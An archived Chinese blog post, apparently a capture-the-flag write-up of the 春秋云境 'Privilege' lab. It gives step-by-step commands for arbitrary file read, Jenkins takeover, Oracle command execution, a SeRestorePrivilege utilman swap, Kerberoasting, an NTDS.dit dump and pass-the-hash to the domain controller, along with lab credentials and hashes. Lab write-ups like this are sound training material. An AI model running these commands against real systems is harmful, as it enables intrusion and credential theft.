---
title: 春秋云境 Privilege
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/chunqiu_Privilege.html
published_at: '2024-09-22'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 笔记
- 渗透
summary: 整理的笔记
license: 版权归原作者所有
content_hash: sha256:7bd88a35acbd3b32922e79bd6f8a775ca5cdc37418cae1c1302d71ef3cb9fb45
---

> **原文标题**：春秋云境 Privilege
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/chunqiu_Privilege.html>
> **发布日期**：2024-09-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Privilege

## flag01

```bash
39.99.141.81:8080 open
39.99.141.81:80 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.99.141.81:8080  code:403 len:548    title:None
[*] WebTitle http://39.99.141.81       code:200 len:54646  title:XR SHOP
[+] PocScan http://39.99.141.81/www.zip poc-yaml-backup-file
```

扫出来两个网站，还有一个www泄露，在tools里面有一个任意文件读取

```php
<?php
$logfile = rawurldecode( $_GET['logfile'] );
// Make sure the file is exist.
if ( file_exists( $logfile ) ) {
  // Get the content and echo it.
  $text = file_get_contents( $logfile );
  echo( $text );
}
exit;
```

可以读取到第一个flag

```bash
http://ip/tools/content-log.php?logfile=../../../../../../../../../../../users/administrator/flag/flag01.txt
```

## flag02

根据提示可以继续分析

```bash
请获取 XR Shop 官网源码的备份文件，并尝试获得系统上任意文件读取的能力。并且，管理员在配置 Jenkins 时，仍然选择了使用初始管理员密码，请尝试读取该密码并获取 Jenkins 服务器权限。Jenkins 配置目录为 C:\ProgramData\Jenkins\.jenkins。
```

通过任意文件读取读取到了Jenkins的初始密码

```apache
admin/510235cf43f14e83b88a9f144199655b
```

jenkins后台命令执行

```bash
println "net user Chu0 whoami@666 /add".execute().text
println "net localgroup administrators Chu0 /add".execute().text
```

添加用户rdp上去，搭建代理，扫描内网

```bash
172.22.14.7:445 open
172.22.14.7:8080 open
172.22.14.31:1521 open
172.22.14.7:3306 open
172.22.14.46:445 open
172.22.14.31:445 open
172.22.14.11:445 open
172.22.14.46:139 open
172.22.14.31:139 open
172.22.14.11:139 open
172.22.14.7:139 open
172.22.14.46:135 open
172.22.14.31:135 open
172.22.14.11:135 open
172.22.14.7:135 open
172.22.14.46:80 open
172.22.14.16:80 open
172.22.14.7:80 open
172.22.14.16:22 open
172.22.14.16:8060 open
172.22.14.11:88 open
172.22.14.16:9094 open
[*] alive ports len is: 22
start vulscan
[*] WebTitle http://172.22.14.7:8080   code:403 len:548    title:None
[*] NetInfo
[*]172.22.14.31
   [->]XR-ORACLE
   [->]172.22.14.31
[*] NetInfo
[*]172.22.14.11
   [->]XR-DC
   [->]172.22.14.11
[*] NetBios 172.22.14.46    XIAORANG\XR-0923
[*] NetInfo
[*]172.22.14.7
   [->]XR-JENKINS
   [->]172.22.14.7
[*] NetInfo
[*]172.22.14.46
   [->]XR-0923
   [->]172.22.14.46
[*] NetBios 172.22.14.11    [+] DC:XIAORANG\XR-DC
[*] WebTitle http://172.22.14.46       code:200 len:703    title:IIS Windows Server
[*] WebTitle http://172.22.14.16:8060  code:404 len:555    title:404 Not Found
[*] NetBios 172.22.14.31    WORKGROUP\XR-ORACLE
[*] WebTitle http://172.22.14.16       code:302 len:99     title:None 跳转url: http://172.22.14.16/users/sign_in
[*] WebTitle http://172.22.14.7        code:200 len:54603  title:XR SHOP
[*] WebTitle http://172.22.14.16/users/sign_in code:200 len:34961  title:Sign in · GitLab
[+] PocScan http://172.22.14.7/www.zip poc-yaml-backup-file
```

发现里面有一个gitlab，根据提示去找对应的tokenC:/ProgramData/Jenkins/.jenkins/credentials.xml，结果如下

```bash
{AQAAABAAAAAg9+7GBocqYmo0y3H+uDK9iPsvst95F5i3QO3zafrm2TC5U24QCq0zm/GEobmrmLYh}
```

解密得到明文

```bash
println(hudson.util.Secret.fromString("{AQAAABAAAAAg9+7GBocqYmo0y3H+uDK9iPsvst95F5i3QO3zafrm2TC5U24QCq0zm/GEobmrmLYh}").getPlainText())

[REDACTED_GITLAB_TOKEN]
```

拉去对应的项目

```bash
curl --header "PRIVATE-TOKEN:[REDACTED_GITLAB_TOKEN]" "http://172.22.14.16/api/v4/projects"
```

获取对应项目的仓库地址

![image-20240921232725600](./images/01.png)

拉取对应项目

```bash
proxychains git clone http://gitlab.xiaorang.lab:[REDACTED_GITLAB_TOKEN]@172.22.14.16/xrlab/internal-secret.git
proxychains git clone http://gitlab.xiaorang.lab:[REDACTED_GITLAB_TOKEN]@172.22.14.16/xrlab/xradmin.git
proxychains git clone http://gitlab.xiaorang.lab:[REDACTED_GITLAB_TOKEN]@172.22.14.16/xrlab/awenode.git
proxychains git clone http://gitlab.xiaorang.lab:[REDACTED_GITLAB_TOKEN]@172.22.14.16/xrlab/xrwiki.git
proxychains git clone http://gitlab.xiaorang.lab:[REDACTED_GITLAB_TOKEN]@172.22.14.16/gitlab-instance-23352f48/Monitoring.git
```

在xradmin中的ruoyi-admin/src/main/resources/application-druid.yml找到oracle账号密码

```bash
url: jdbc:oracle:thin:@172.22.14.31:1521/orcl
username: xradmin
password: fcMyE8t9E4XdsKf
```

利用此用户直接命令执行

```bash
proxychains4 odat dbmsscheduler -s 172.22.14.31 -p 1521 -d ORCL -U xradmin -P fcMyE8t9E4XdsKf --sysdba --exec 'net user Chu0 whoami@666 /add'
proxychains4 odat dbmsscheduler -s 172.22.14.31 -p 1521 -d ORCL -U xradmin -P fcMyE8t9E4XdsKf --sysdba --exec 'net localgroup administrators Chu0 /add'
```

rdp上去可以拿到flag

## flag03

internal-secret里面有一组账号密码

```bash
XR-0923 | zhangshuai | wSbEajHzZs
```

查看用户组

```bash
net user zhangshuai
```

结果如下

```bash
本地组成员             *Remote Desktop Users *Remote Management Use
```

由于属于Remote Management Use，所以可以使用evil-winrm连接机器

```bash
proxychains4 evil-winrm -i 172.22.14.46 -u zhangshuai -p wSbEajHzZs
```

机器名和域内机器一样，尝试rdp成功，查看权限存在SeRestorePrivilege权限

```bash
*Evil-WinRM* PS C:\Users\zhangshuai\Documents> whoami /priv

特权信息
----------------------

特权名                        描述           状态
============================= ============== ======
SeRestorePrivilege            还原文件和目录 已启用
SeChangeNotifyPrivilege       绕过遍历检查   已启用
SeIncreaseWorkingSetPrivilege 增加进程工作集 已启用
```

发现存在SeRestorePrivilege权限，尝试使用此权限提权，这里如果要上线的话，记得用cmd /c 123.exe执行

```bash
ren utilman.exe utilman.old
ren cmd.exe utilman.exe
```

将用户锁定然后按WIN+u即可得到system权限，拿到flag3

## flag04

向域控查询注册了SPN的用户

```bash
proxychains4 impacket-GetUserSPNs xiaorang.lab/'XR-0923$' -hashes :1039312ceea16360a67467f2f66c0c37 -dc-ip 172.22.14.11
```

获取此用户的ST

```bash
proxychains4 impacket-GetUserSPNs xiaorang.lab/'XR-0923$' -hashes :1039312ceea16360a67467f2f66c0c37 -dc-ip 172.22.14.11 -request-user tianjing
```

对获取的哈希进行爆破

```apache
hashcat -a 0 -m 13100 hash.txt ./rockyou.txt
```

结果如下

```bash
tianjing/DPQSXSXgh2
```

尝试rdp上去看看，发现上不去，由于靶机开启了5985端口，所以依然可以使用evil-winrm进行登录

```arcade
proxychains4 evil-winrm -i 172.22.14.11 -u tianjing -p DPQSXSXgh2 2> /dev/null
```

还是得提权

```bash
*Evil-WinRM* PS C:\Users\public> whoami /priv

特权信息
----------------------

特权名                        描述             状态
============================= ================ ======
SeMachineAccountPrivilege     将工作站添加到域 已启用
SeBackupPrivilege             备份文件和目录   已启用
SeRestorePrivilege            还原文件和目录   已启用
SeShutdownPrivilege           关闭系统         已启用
SeChangeNotifyPrivilege       绕过遍历检查     已启用
SeIncreaseWorkingSetPrivilege 增加进程工作集   已启用
```

可以看到SeBackupPrivilege和SeRestorePrivilege状态是Enabled

创建文件raj.dsh

```gams
set context persistent nowriters
add volume c: alias raj
create
expose %raj% z:
```

进行格式转换

```gcode
unix2dos raj.dsh
```

先在c盘根目录创建一个文件夹

```arduino
mkdir Chu0
```

上传此文件

```nginx
upload raj.dsh
```

执行命令，跟着来就行

```gauss
diskshadow /s raj.dsh
robocopy /b z:\windows\ntds . ntds.dit
reg save hklm\system c:\Chu0\system
```

将这俩文件下载下来

```clean
download ntds.dit
download system
```

获取哈希

```bash
impacket-secretsdump -ntds ntds.dit -system system local
```

```apache
Administrator:500:aad3b435b51404eeaad3b435b51404ee:70c39b547b7d8adec35ad7c09fb1d277:::
```

PTH过去拿到最后一个flag

```bash
proxychains4 impacket-smbexec -hashes :70c39b547b7d8adec35ad7c09fb1d277 xiaorang.lab/administrator@172.22.14.11 -codec gbk
```
